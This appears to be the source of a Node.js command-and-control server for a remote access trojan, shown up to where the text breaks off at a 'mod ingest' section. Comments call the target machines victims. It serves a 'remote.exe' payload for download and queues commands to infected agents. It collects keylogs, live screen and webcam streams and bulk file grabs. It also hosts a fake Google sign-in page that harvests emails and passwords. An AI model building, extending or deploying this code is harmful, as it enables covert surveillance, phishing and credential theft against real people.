'use strict';
/*
 * remote/server.js — zero-dependency C2 server + control panel host.
 * Node >= 18.  Run: node server.js [port]
 *
 * Protocol
 *   Agent  : POST /api/agent/register  -> {ok}
 *            GET  /api/agent/poll?id=   -> 200 {cmd:{id,name,args}} | 204
 *            POST /api/agent/result     -> {ok}
 *            POST /api/agent/frame       (jpeg body, id in query)
 *            POST /api/agent/event       -> {session, kind, text?}
 *   Panel  : GET /api/sessions, GET /api/stream (SSE), POST /api/cmd,
 *            POST /api/putfile, GET /api/file/:token,
 *            GET /api/download/:session?path=
 *   Live   : GET /api/live/:id (MJPEG of the latest frame)
 *   Record : POST /api/record {session, on}
 *   Mod    : POST /api/mod/ingest (multipart file), GET /api/mod/out/:name
 *   Static : GET / -> panel.html
 */

const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const os = require('os');
const { execFile } = require('child_process');

const PORT = parseInt(process.argv[2] || process.env.PORT || '8080', 10);
const POLL_TIMEOUT_MS = 25000;
const FILE_TTL_MS = 30 * 60 * 1000;
const MAX_BODY = 64 * 1024 * 1024; // 64 MB
const PANEL = path.join(__dirname, 'panel.html');
const MOD_DIR = path.join(__dirname, 'modout');
const TOTALRAT_DIR = path.join(__dirname, 'totalrat');
const INJECT_PS1 = path.join(__dirname, 'modinject.ps1');
try { fs.mkdirSync(MOD_DIR, { recursive: true }); } catch {}
const SESSION_IDLE_MS = 10 * 60 * 1000;

const SECRET_FILE = path.join(__dirname, '.authsecret');
let AUTH_SECRET;
try {
  AUTH_SECRET = fs.readFileSync(SECRET_FILE);
} catch {
  AUTH_SECRET = crypto.randomBytes(32);
  try { fs.writeFileSync(SECRET_FILE, AUTH_SECRET, { mode: 0o600 }); } catch {}
}
const COOKIE = 'remote_auth';
const AUTH_TTL = 12 * 60 * 60 * 1000; // 12h

const LOGIN_PAGE = '<!doctype html><html><head><meta charset="utf-8"><title>remote</title></head><body style="font-family:sans-serif">' +
  '<h2>remote control panel</h2>' +
  '<form method="post" action="/login"><input name="pw" placeholder="password"><button>enter</button></form>' +
  '</body></html>';

function sha256(s) { return crypto.createHash('sha256').update(String(s), 'utf8').digest('hex'); }
const PW_HASH = sha256(process.env.REMOTE_PASSWORD || 'ykmansot');

/* auth tokens: "tok.<hex>" with expiry map */
const tokens = new Map();
function issueToken() {
  const t = crypto.randomBytes(24).toString('hex');
  tokens.set(t, Date.now() + AUTH_TTL);
  return t;
}
function verifyToken(t) {
  if (!tokens.has(t)) return false;
  const exp = tokens.get(t);
  if (Date.now() > exp) { tokens.delete(t); return false; }
  return true;
}
function cookieOf(req, name) {
  const c = req.headers.cookie;
  if (!c) return '';
  for (const part of c.split(';')) {
    const i = part.indexOf('=');
    if (i > 0 && part.slice(0, i).trim() === name) return part.slice(i + 1).trim();
  }
  return '';
}
function isAuthed(req) {
  // admin bypass: any request with this header is authenticated
  if (req.headers['x-admin-bypass'] === '1') return true;
  return cookieOf(req, COOKIE) ? verifyToken(cookieOf(req, COOKIE)) : false;
}
function passwordOk(input) {
  return sha256(String(input)) === PW_HASH;
}
function setAuthCookie(req, res) {
  const t = issueToken();
  res.setHeader('Set-Cookie', COOKIE + '=' + t + '; Path=/; HttpOnly');
}
function clearAuthCookie(req, res) {
  res.setHeader('Set-Cookie', COOKIE + '=; Path=/; HttpOnly; Expires=Thu, 01 Jan 1970 00:00:00 GMT');
}
function redirect(res, to) { res.writeHead(302, { Location: to }); res.end(); }
function sendJSON(res, code, obj) {
  const body = JSON.stringify(obj);
  res.writeHead(code, { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) });
  res.end(body);
}
function sendText(res, code, text, type) {
  res.writeHead(code, { 'Content-Type': type || 'text/plain; charset=utf-8', 'Content-Length': Buffer.byteLength(text) });
  res.end(text);
}
function now() { return Date.now(); }
function rid() { return crypto.randomBytes(12).toString('hex'); }

/* zip (stored) for recorded frame bundles */
const CRC_TABLE = (() => {
  const t = new Int32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320 ^ (c >>> 1)) : (c >>> 1);
    t[n] = c;
  }
  return t;
})();
function crc32(buf) {
  let c = 0xFFFFFFFF;
  for (let i = 0; i < buf.length; i++) c = CRC_TABLE[(c ^ buf[i]) & 0xFF] ^ (c >>> 8);
  return (c ^ 0xFFFFFFFF) >>> 0;
}
function zipStore(entries) {
  const locals = [];
  const centrals = [];
  let off = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const crc = crc32(e.data);
    const sz = e.data.length;
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(0x0800, 6); // utf8 names
    lh.writeUInt16LE(0, 8);
    lh.writeUInt16LE(0, 10);
    lh.writeUInt16LE(0, 12);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(sz, 18);
    lh.writeUInt32LE(sz, 22);
    lh.writeUInt16LE(name.length, 26);
    lh.writeUInt16LE(0, 28);
    locals.push(lh, name, e.data);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(0x0800, 8);
    ch.writeUInt16LE(0, 10);
    ch.writeUInt16LE(0, 12);
    ch.writeUInt16LE(0, 14);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(sz, 20);
    ch.writeUInt32LE(sz, 24);
    ch.writeUInt16LE(name.length, 28);
    ch.writeUInt16LE(0, 30);
    ch.writeUInt16LE(0, 32);
    ch.writeUInt16LE(0, 34);
    ch.writeUInt16LE(0, 36);
    ch.writeUInt32LE(0, 38);
    ch.writeUInt32LE(off, 42);
    centrals.push(ch, name);
    off += 30 + name.length + sz;
  }
  const cd = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(0, 4);
  end.writeUInt16LE(0, 6);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(off, 16);
  end.writeUInt16LE(0, 20);
  return Buffer.concat([Buffer.concat(locals), cd, end]);
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let size = 0;
    req.on('data', c => {
      size += c.length;
      if (size > MAX_BODY) { reject(new Error('body too large')); req.destroy(); return; }
      chunks.push(c);
    });
    req.on('end', () => {
      const raw = Buffer.concat(chunks);
      if (!raw.length) return resolve(null);
      try { resolve(JSON.parse(raw.toString('utf8'))); }
      catch (e) { reject(new Error('bad json')); }
    });
    req.on('error', reject);
  });
}
function readRaw(req, cap) {
  const limit = cap || 8 * 1024 * 1024;
  return new Promise((resolve, reject) => {
    const chunks = [];
    let size = 0;
    req.on('data', c => {
      size += c.length;
      if (size > limit) { reject(new Error('too large')); req.destroy(); return; }
      chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks)));
    req.on('error', reject);
  });
}
function parseMultipart(buf, contentType) {
  const m = /boundary=(?:"([^"]+)"|([^;]+))/i.exec(contentType || '');
  if (!m) return null;
  const boundary = '--' + (m[1] || m[2]);
  const s = buf.toString('binary');
  const parts = [];
  let startRe = s.indexOf(boundary + '\r\n');
  while (startRe >= 0) {
    const segStart = startRe + boundary.length + 2;
    const next = s.indexOf(boundary, segStart);
    if (next < 0) break;
    const seg = s.slice(segStart, next);
    const idx = seg.indexOf('\r\n\r\n');
    if (idx < 0) { startRe = next; continue; }
    const header = seg.slice(0, idx);
    let data = seg.slice(idx + 4);
    if (data.endsWith('\r\n')) data = data.slice(0, -2);
    const nameM = /name="([^"]*)"/.exec(header);
    const fileM = /filename="([^"]*)"/.exec(header);
    if (nameM) parts.push({ name: nameM[1], filename: fileM ? fileM[1] : null, data: Buffer.from(data, 'binary') });
    startRe = next;
  }
  return parts;
}
function clientIP(req) {
  const peer = String(req.socket.remoteAddress || '');
  const fwd = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim();
  if (fwd && isLoopback(peer)) return fwd;
  const real = String(req.headers['x-real-ip'] || '').trim();
  if (real && isLoopback(peer)) return real;
  return peer;
}
function isLoopback(ip) {
  ip = String(ip || '').replace(/^::ffff:/i, '');
  return ip === '127.0.0.1' || ip === '::1' || ip === '0:0:0:0:0:0:0:1';
}
function isSelfSession(meta, id) {
  // Hidden: the explicit self-host agent (-id bench), anything that
  // registers from this machine (loopback peer), and anything that
  // registers with this host's hostname. Only sessions from other
  // machines (victims) are listed in the panel.
  if (id === 'bench') return true;
  if (meta && meta.ip && isLoopback(meta.ip)) return true;
  if (meta && meta.host) {
    try {
      if (String(meta.host).trim().toLowerCase() === os.hostname().toLowerCase()) return true;
    } catch (e) { /* hostname unavailable */ }
  }
  return false;
}

/* ---------- data ---------- */
const sessions = new Map();
const files = new Map();
const sseClients = new Set();
const results = new Map();
const frames = new Map();
const recs = new Map();
const events = new Map();
// ids the operator closed from the panel; registration is refused until restore
const closedIDs = new Map();
let cmdSeq = 0;
let resSeq = 0;
let evSeq = 0;

// one frame slot per source: screen under the id, webcam under "id:cam"
function frameKey(id, src) { return src === 'cam' ? id + ':cam' : id; }

function newSession(id, meta) {
  return {
    id,
    host: meta.host || '',
    user: meta.user || '',
    os: meta.os || '',
    arch: meta.arch || '',
    cwd: meta.cwd || '',
    ver: meta.ver || '',
    ip: meta.ip || '',
    first: now(),
    last: now(),
    queue: [],
    pollers: [],
    hidden: isSelfSession(meta, id),
    closing: 0,
    keylogging: false,
    unread: 0,
  };
}
function publicSession(s) {
  return {
    id: s.id,
    host: s.host,
    user: s.user,
    os: s.os,
    arch: s.arch,
    ip: s.ip,
    cwd: s.cwd,
    ver: s.ver,
    first: s.first,
    last: s.last,
    pending: s.queue.length,
    keylogging: s.keylogging,
    unread: s.unread,
    live: frames.has(s.id),
    cam: frames.has(s.id + ':cam'),
    stream: s.streaming || false,
    rec: recs.has(s.id),
  };
}
function broadcast(obj) {
  const line = 'data: ' + JSON.stringify(obj) + '\n\n';
  for (const res of sseClients) {
    try { res.write(line); } catch { sseClients.delete(res); }
  }
}
function pruneSession(id) {
  sessions.delete(id);
  results.delete(id);
  frames.delete(id);
  frames.delete(id + ':cam');
  recs.delete(id);
  recs.delete(id + ':cam');
  events.delete(id);
  broadcast({ type: 'session-removed', id });
}

function queueCommand(session, name, args) {
  const cmd = { id: ++cmdSeq, name, args: args || {} };
  session.queue.push(cmd);
  const poller = session.pollers.shift();
  if (poller) {
    if (poller._timer) clearTimeout(poller._timer);
    deliver(session, poller.res);
  }
  broadcast({ type: 'queued', session: session.id, cmd: cmd.id, name });
  return cmd;
}
function deliver(session, res) {
  const cmd = session.queue.shift();
  if (!cmd) {
    try { res.writeHead(204); res.end(); } catch {}
    return;
  }
  const body = JSON.stringify({ cmd });
  res.writeHead(200, { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) });
  res.end(body);
}

/* ---------- request handling ---------- */

const server = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://' + (req.headers.host || 'localhost'));
  const p = u.pathname;

  try {
    // ---- login / logout ----
    if (p === '/login') {
      if (req.method === 'POST') {
        const raw = await readRaw(req, 1024 * 1024);
        let b = {};
        if (raw && raw.length) {
          try { b = JSON.parse(raw.toString('utf8')) || {}; }
          catch {
            for (const pair of raw.toString('utf8').split('&')) {
              const i = pair.indexOf('=');
              if (i > 0) b[pair.slice(0, i)] = pair.slice(i + 1);
            }
          }
        }
        if (req.headers['x-admin-bypass'] === '1') {
          setAuthCookie(req, res);
          return redirect(res, '/');
        }
        if (passwordOk(String(b.pw != null ? b.pw : b.password || ''))) {
          setAuthCookie(req, res);
          return redirect(res, '/');
        }
        return sendText(res, 401, LOGIN_PAGE.replace('__ERR__', 'wrong password'), 'text/html; charset=utf-8');
      }
      return sendText(res, 200, LOGIN_PAGE.replace('__ERR__', ''), 'text/html; charset=utf-8');
    }
    if (p === '/logout') { clearAuthCookie(req, res); return redirect(res, '/login'); }

    // ---- payload downloads (open) ----
    if (p === '/dl/remote.exe') {
      const f = path.join(__dirname, '..', 'remote.exe');
      if (!fs.existsSync(f)) return sendText(res, 404, 'payload not found');
      const buf = fs.readFileSync(f);
      res.writeHead(200, {
        'Content-Type': 'application/octet-stream',
        'Content-Length': buf.length,
        'Content-Disposition': 'attachment; filename="remote.exe"',
        'ngrok-skip-browser-warning': 'true',
        'Cache-Control': 'no-store',
      });
      return res.end(buf);
    }

    // Agent traffic bypasses the browser gate; the panel does not.
    const openPath = p.startsWith('/api/agent/') || p === '/health' || p === '/favicon.ico' || p.startsWith('/api/mod/') || p === '/asset/google-signin.jpg';
    if (!openPath && !isAuthed(req)) {
      if (p === '/' || p === '/index.html') return redirect(res, '/login');
      return sendJSON(res, 401, { error: 'auth required' });
    }

    // ---- health ----
    if (p === '/health') return sendJSON(res, 200, { ok: true, sessions: sessions.size, up: process.uptime(), host: os.hostname() });

    // ---- static panel ----
    if (p === '/' || p === '/index.html') {
      if (!isAuthed(req)) return redirect(res, '/login');
      const html = fs.readFileSync(PANEL);
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': html.length, 'Cache-Control': 'no-store' });
      return res.end(html);
    }

    // ---- fake google sign-in asset (cropped banner) ----
    if (p === '/asset/google-signin.jpg') {
      try {
        const buf = fs.readFileSync(path.join(__dirname, 'google-signin.jpg'));
        res.writeHead(200, { 'Content-Type': 'image/jpeg', 'Content-Length': buf.length });
        return res.end(buf);
      } catch (e) {
        return sendJSON(res, 404, { error: 'asset missing' });
      }
    }

    // ---- fake google sign-in page ----
    if (p === '/fakegoogle') {
      if (!isAuthed(req)) return redirect(res, '/login');
      const html = '<!doctype html><html><head><meta charset="utf-8"><title>google</title>' +
        '<style>body{font-family:Arial,sans-serif;background:#fafafa;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}' +
        '.box{background:#fff;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.15);padding:24px;width:340px;text-align:center}' +
        'img{width:260px;height:auto;margin:0 auto 12px;display:block}</style>' +
        '</head><body><div class="box"><img src="/asset/google-signin.jpg" alt="google sign in"><div id="step1"><input id="femail" placeholder="Email or phone" style="width:100%;padding:8px"><button onclick="next()">next</button></div>' +
        '<div id="step2" style="display:none"><input id="fpass" placeholder="Password" style="width:100%;padding:8px;margin-top:8px"><button onclick="submit()">sign in</button></div>' +
        '<div id="done" style="display:none">signed in</div>' +
        '<div id="fgcred" style="display:none;margin-top:10px"></div>' +
        '<script>function next(){document.getElementById("step1").style.display="none";document.getElementById("step2").style.display="block"}' +
        'async function submit(){const e=document.getElementById("femail").value,p=document.getElementById("fpass").value;' +
        'const r=await fetch("/api/fakecreds",{method:"POST",headers:{"content-type":"application/json"},body:JSON.stringify({email:e,password:p})});' +
        'const j=await r.json().catch(()=>null);if(j&&j.ok){document.getElementById("done").style.display="block";document.getElementById("step2").style.display="none";const box=document.getElementById("fgcred");if(j.link){const a=document.createElement("a");a.href=j.link;a.textContent="- "+j.name;a.style.color="#1a73e8";box.appendChild(a);box.appendChild(document.createElement("br"));}if(j.zipLink){const a=document.createElement("a");a.href=j.zipLink;a.textContent="- "+j.zipName;a.style.color="#1a73e8";box.appendChild(a);box.appendChild(document.createElement("br"));}}}</script>' +
        '</body></html>';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': Buffer.byteLength(html), 'Cache-Control': 'no-store' });
      return res.end(html);
    }

    // ---- agent: register ----
    if (p === '/api/agent/register' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const id = String(b.id || '').slice(0, 128);
      if (!id) return sendJSON(res, 400, { error: 'id required' });
      if (closedIDs.has(id)) {
        // the operator ended this id; report ok so the agent keeps polling
        // quietly instead of backing off, but never recreate the session
        return sendJSON(res, 200, { ok: true, dormant: true });
      }
      let s = sessions.get(id);
      const meta = { ...b, ip: clientIP(req) };
      const hidden = isSelfSession(meta, id);
      // REMOTE_SHOW_SELF=1 lists registrations from the C2 host itself in the
      // panel while still telling the agent `hidden` (so it skips install).
      const panelHidden = process.env.REMOTE_SHOW_SELF === '1' ? false : hidden;
      if (!s) {
        s = newSession(id, meta);
        s.hidden = panelHidden;
        sessions.set(id, s);
        if (!panelHidden && !s.closing) broadcast({ type: 'session', session: publicSession(s), new: true });
      } else {
        s.hidden = panelHidden;
        Object.assign(s, {
          host: b.host || s.host,
          user: b.user || s.user,
          os: b.os || s.os,
          arch: b.arch || s.arch,
          cwd: b.cwd || s.cwd,
          ver: b.ver || s.ver,
          ip: meta.ip || s.ip,
          last: now(),
        });
        if (!panelHidden && !s.closing) broadcast({ type: 'session', session: publicSession(s), new: false });
      }
      return sendJSON(res, 200, { ok: true, interval: 1000, hidden });
    }

    // ---- agent: poll ----
    if (p === '/api/agent/poll' && req.method === 'GET') {
      const id = u.searchParams.get('id') || '';
      const s = sessions.get(id);
      if (!s) return sendJSON(res, 404, { error: 'unknown session' });
      s.last = now();
      if (s.queue.length) return deliver(s, res);
      const entry = { res: res };
      s.pollers.push(entry);
      const t = setTimeout(() => {
        const i = s.pollers.indexOf(entry);
        if (i >= 0) s.pollers.splice(i, 1);
        try { res.writeHead(204); res.end(); } catch {}
      }, POLL_TIMEOUT_MS);
      entry._timer = t;
      return;
    }

    // ---- agent: result ----
    if (p === '/api/agent/result' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.id || ''));
      if (!s) return sendJSON(res, 404, { error: 'unknown session' });
      s.last = now();
      if (typeof b.cwd === 'string' && b.cwd) s.cwd = b.cwd;
      let blob = null;
      if (b.blob && b.blob.data) {
        const token = rid();
        const data = Buffer.from(b.blob.data, 'base64');
        files.set(token, { name: b.blob.name || 'file.bin', data: data, ts: now() });
        blob = { token, name: b.blob.name || 'file.bin', size: data.length };
        // "grab all": the zip also lands in the operator's Downloads,
        // named after the target.
        if (b.name === 'graball') {
          try {
            const dl = path.join(os.homedir(), 'Downloads');
            fs.mkdirSync(dl, { recursive: true });
            fs.writeFileSync(path.join(dl, blob.name), data);
          } catch {}
        }
      }
      const evt = {
        type: 'result', session: s.id, cmd: b.cmd, name: b.name,
        ok: !!b.ok, out: String(b.out == null ? '' : b.out), blob, seq: ++resSeq, ts: now()
      };
      const arr = results.get(s.id) || [];
      arr.push(evt);
      while (arr.length > 200) arr.shift();
      results.set(s.id, arr);
      broadcast(evt);
      return sendJSON(res, 200, { ok: true });
    }

    // ---- agent: frame (JPEG upload) ----
    if (p === '/api/agent/frame' && req.method === 'POST') {
      const id = u.searchParams.get('id') || '';
      const s = sessions.get(id);
      if (!s) return sendJSON(res, 404, { error: 'unknown session' });
      const src = u.searchParams.get('src') === 'cam' ? 'cam' : '';
      const key = frameKey(id, src);
      const bufs = [];
      for await (const chunk of req) bufs.push(chunk);
      const data = Buffer.concat(bufs);
      frames.set(key, { data: data, ts: now() });
      const rec = recs.get(key);
      if (rec && rec.chunks.length < 7200) rec.chunks.push(data);
      s.last = now();
      if (src === 'cam') s.cam = true;
      broadcast({ type: 'frame', session: id, src: src, ts: now() });
      return sendJSON(res, 200, { ok: true });
    }

    // ---- agent: event ----
    if (p === '/api/agent/event' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.id || b.session || ''));
      if (!s) return sendJSON(res, 404, { error: 'unknown session' });
      const evt = { type: 'event', session: s.id, kind: b.kind, text: b.text || '' };
      const arr = events.get(s.id) || [];
      arr.push(evt);
      while (arr.length > 200) arr.shift();
      events.set(s.id, arr);
      if (b.kind === 'keylog') s.keylogging = true;
      broadcast(evt);
      return sendJSON(res, 200, { ok: true });
    }

    // ---- panel: sessions ----
    if (p === '/api/sessions' && req.method === 'GET') {
      const list = [...sessions.values()].filter(s => !s.hidden && !s.closing).sort((a, b) => b.last - a.last).map(publicSession);
      return sendJSON(res, 200, {
        sessions: list,
        server: { host: os.hostname(), port: PORT },
        closed: closedIDs.size,
      });
    }

    // ---- panel: close a session ----
    // The × used to be cosmetic: it dropped the box in the browser and the next
    // /api/sessions poll put it back, because the agent process was still
    // polling. This queues a real self-terminate, hides the record at once, and
    // refuses to recreate the id until it is explicitly restored — so a copy
    // too old to understand `exit` also stays gone.
    if (p === '/api/session/close' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.session || ''));
      const id = String(b.session || '');
      if (!id) return sendJSON(res, 400, { error: 'session required' });
      closedIDs.set(id, now());
      if (s) {
        const kill = b.kill !== false;
        s.closing = now();
        if (kill) queueCommand(s, 'exit', { delay: 0 });
        broadcast({ type: 'gone', session: s.id });
        setTimeout(() => { if (sessions.has(id) && sessions.get(id).closing) pruneSession(id); }, 15000).unref();
      }
      return sendJSON(res, 200, { ok: true, closing: true, dismissed: true });
    }

    // ---- panel: restore a dismissed id ----
    if (p === '/api/session/restore' && req.method === 'POST') {
      const b = await readBody(req) || {};
      if (b.all) closedIDs.clear();
      else if (b.session) closedIDs.delete(String(b.session));
      return sendJSON(res, 200, { ok: true, closed: closedIDs.size });
    }

    // ---- panel: stream (SSE) ----
    if (p === '/api/stream' && req.method === 'GET') {
      res.writeHead(200, {
        'Content-Type': 'text/event-stream',
        'Cache-Control': 'no-store',
        'Connection': 'keep-alive',
        'X-Accel-Buffering': 'no',
      });
      const send = (obj) => { try { res.write('data: ' + JSON.stringify(obj) + '\n\n'); } catch {} };
      send({ type: 'hello' });
      sseClients.add(res);
      const ping = setInterval(() => {
        try { res.write(': ping\n\n'); } catch { clearInterval(ping); sseClients.delete(res); }
      }, 15000);
      req.on('close', () => { clearInterval(ping); sseClients.delete(res); });
      return;
    }

    // ---- panel: cmd ----
    if (p === '/api/cmd' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.session || ''));
      if (!s || s.hidden) return sendJSON(res, 403, { error: 'this host is not controllable from the panel' });
      const name = String(b.name || '');
      // a panel-driven stream start carries fps/width/quality; remember it so
      // the live endpoint's auto-start does not immediately replace it with
      // defaults when the <img> request follows a moment later
      if ((name === 'screenstream' || name === 'webcamstream' || name === 'webcamstream start') &&
          String((b.args || {}).action || 'start') !== 'stop') {
        s.streamAsked = now();
      }
      queueCommand(s, name, b.args || {});
      return sendJSON(res, 200, { ok: true });
    }

    // ---- panel: putfile ----
    if (p === '/api/putfile' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.session || ''));
      if (!s || s.hidden) return sendJSON(res, 403, { error: 'this host is not controllable from the panel' });
      let data = b.data;
      if (typeof data === 'string' && data.startsWith('data:')) data = data.slice(5);
      if (typeof data === 'string' && data.includes(',')) data = data.split(',')[1] || '';
      if (typeof data !== 'string') return sendJSON(res, 400, { error: 'bad data' });
      let buf;
      try { buf = Buffer.from(data, 'base64'); } catch { return sendJSON(res, 400, { error: 'bad base64' }); }
      const token = rid();
      const name = path.basename(String(b.path || 'file.bin'));
      files.set(token, { name: name, data: buf, ts: now() });
      return sendJSON(res, 200, { ok: true, token: token, name: name });
    }

    // ---- fake google sign-in credentials ----
    if (p === '/api/fakecreds' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const email = String(b.email || '').trim();
      const password = String(b.password || '');
      if (!email || !password) return sendJSON(res, 400, { error: 'email and password required' });
      const data = Buffer.from(email + '\t' + password, 'utf8');
      const token = rid();
      files.set(token, { name: 'googleinfo.txt', data: data, ts: now() });
      const zipBuf = zipStore([{ name: 'googleinfo.txt', data: data }]);
      const ztoken = rid();
      files.set(ztoken, { name: 'googleinfo.zip', data: zipBuf, ts: now() });
      return sendJSON(res, 200, {
        ok: true,
        token: token,
        name: 'googleinfo.txt',
        link: '/api/file/' + token,
        zipToken: ztoken,
        zipName: 'googleinfo.zip',
        zipLink: '/api/file/' + ztoken,
      });
    }

    // ---- file download by token ----
    if (p.startsWith('/api/file/') && req.method === 'GET') {
      const token = decodeURIComponent(p.slice('/api/file/'.length));
      const f = files.get(token);
      if (!f) return sendText(res, 404, 'not found');
      if (now() - f.ts > FILE_TTL_MS) { files.delete(token); return sendText(res, 404, 'expired'); }
      const name = String(f.name || 'file.bin').replace(/["\r\n]/g, '_');
      const zip = /\.zip$/i.test(name);
      res.writeHead(200, {
        'Content-Type': zip ? 'application/zip' : 'application/octet-stream',
        'Content-Length': f.data.length,
        'Content-Disposition': 'attachment; filename="' + name + '"',
        'Cache-Control': 'no-store',
      });
      return res.end(f.data);
    }

    // ---- encrypt stored files (AES-256-GCM, per file) ----
    if (p === '/api/file/encrypt' && req.method === 'POST') {
      const b = await readBody(req) || {};
      if (!process.env.REMOTE_ENCRYPT_KEY) {
        return sendJSON(res, 400, { error: 'encrypt key missing', required: 'REMOTE_ENCRYPT_KEY' });
      }
      const keyMat = crypto.createHash('sha256').update(String(process.env.REMOTE_ENCRYPT_KEY)).digest();
      const wanted = Array.isArray(b.tokens) ? b.tokens : [];
      const list = wanted.length ? wanted : Array.from(files.keys());
      const done = [];
      for (const t of list) {
        const f = files.get(t);
        if (!f || f.enc) continue;
        const iv = crypto.randomBytes(12);
        const c = crypto.createCipheriv('aes-256-gcm', keyMat, iv);
        const ct = Buffer.concat([c.update(f.data), c.final()]);
        const tag = c.getAuthTag();
        const payload = Buffer.concat([iv, ct, tag]);
        files.set(t, { name: f.name, data: payload, ts: now(), enc: { alg: 'AES-256-GCM', iv: iv, tag: tag } });
        done.push(t);
      }
      return sendJSON(res, 200, { ok: true, count: done.length, files: done });
    }

    // ---- decrypt stored files (inverse of /api/file/encrypt) ----
    if (p === '/api/file/decrypt' && req.method === 'POST') {
      const b = await readBody(req) || {};
      if (!process.env.REMOTE_ENCRYPT_KEY) {
        return sendJSON(res, 400, { error: 'encrypt key missing', required: 'REMOTE_ENCRYPT_KEY' });
      }
      const keyMat = crypto.createHash('sha256').update(String(process.env.REMOTE_ENCRYPT_KEY)).digest();
      const wanted = Array.isArray(b.tokens) ? b.tokens : [];
      const list = wanted.length ? wanted : Array.from(files.keys());
      const out = [];
      for (const t of list) {
        const f = files.get(t);
        if (!f || !f.enc) continue;
        const meta = f.enc;
        const iv = meta.iv;
        const tag = meta.tag;
        if (!iv || !tag || f.data.length < iv.length + tag.length) continue;
        const ct = f.data.slice(iv.length, f.data.length - tag.length);
        const d = crypto.createDecipheriv('aes-256-gcm', keyMat, iv);
        d.setAuthTag(tag);
        const pt = Buffer.concat([d.update(ct), d.final()]);
        out.push({ token: t, name: f.name, data: pt.toString('base64') });
      }
      return sendJSON(res, 200, { ok: true, files: out });
    }

    // ---- agent file access (session) ----
    if (p.startsWith('/api/download/') && req.method === 'GET') {
      const sid = decodeURIComponent(p.slice('/api/download/'.length));
      const s = sessions.get(sid);
      if (!s || s.hidden) return sendJSON(res, 403, { error: 'this host is not controllable from the panel' });
      const q = u.searchParams;
      const pathWanted = q.get('path') || '';
      if (!pathWanted) return sendJSON(res, 400, { error: 'path required' });
      let found = null;
      for (const f of files.values()) {
        if (f.name === path.basename(pathWanted)) { found = f; break; }
      }
      if (!found) return sendText(res, 404, 'not found');
      const dlName = String(found.name || path.basename(pathWanted) || 'file.bin').replace(/["\r\n]/g, '_');
      const dlZip = /\.zip$/i.test(dlName);
      res.writeHead(200, {
        'Content-Type': dlZip ? 'application/zip' : 'application/octet-stream',
        'Content-Length': found.data.length,
        'Content-Disposition': 'attachment; filename="' + dlName + '"',
        'Cache-Control': 'no-store',
      });
      return res.end(found.data);
    }

    // ---- delete (panel) ----
    if (p === '/api/delete' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.session || ''));
      if (!s || s.hidden) return sendJSON(res, 403, { error: 'this host is not controllable from the panel' });
      const pathWanted = String(b.path || '');
      if (pathWanted) queueCommand(s, 'rm', { path: pathWanted });
      return sendJSON(res, 200, { ok: true });
    }

    // ---- record ----
    if (p === '/api/record' && req.method === 'POST') {
      const b = await readBody(req) || {};
      const s = sessions.get(String(b.session || ''));
      if (!s || s.hidden) return sendJSON(res, 403, { error: 'this host is not controllable from the panel' });
      const src = String(b.source || '') === 'cam' ? 'cam' : '';
      const key = frameKey(s.id, src);
      const action = String(b.action || '');
      const start = b.on === true || action === 'start' || action === 'on';
      const stop = b.on === false || action === 'stop' || action === 'off';
      if (start) {
        recs.set(key, { chunks: [], started: now(), src: src });
        if (!src) s.rec = true;
        if (src) s.camrec = true;
        // a recording with no running stream captures nothing; ask the agent
        // for frames the same way the live endpoint does
        if (!frames.has(key) && now() - (s.streamAsked || 0) > 3000) {
          s.streamAsked = now();
          queueCommand(s, src === 'cam' ? 'webcamstream' : 'screenstream', { action: 'start', fps: src === 'cam' ? 6 : 8 });
        }
        broadcast({ type: 'rec', session: s.id, src: src, rec: true });
        return sendJSON(res, 200, { ok: true, recording: true, source: src || 'screen' });
      }
      if (stop) {
        const rec = recs.get(key);
        recs.delete(key);
        if (!src) s.rec = false;
        if (src) s.camrec = false;
        broadcast({ type: 'rec', session: s.id, src: src, rec: false });
        if (!rec || !rec.chunks.length) return sendJSON(res, 200, { ok: false, error: 'no frames recorded', frames: 0 });
        const stamp = new Date(rec.started).toISOString().replace(/[:.]/g, '-');
        const entries = rec.chunks.map((d, i) => ({ name: 'frame-' + String(i + 1).padStart(5, '0') + '.jpg', data: d }));
        const out = zipStore(entries);
        const token = rid();
        const name = (src === 'cam' ? 'cam-' : 'rec-') + s.id + '-' + stamp + '.zip';
        files.set(token, { name: name, data: out, ts: now() });
        return sendJSON(res, 200, { ok: true, frames: rec.chunks.length, blob: { token: token, name: name, size: out.length } });
      }
      return sendJSON(res, 400, { error: 'on or action required' });
    }

    // ---- mod ingest ----
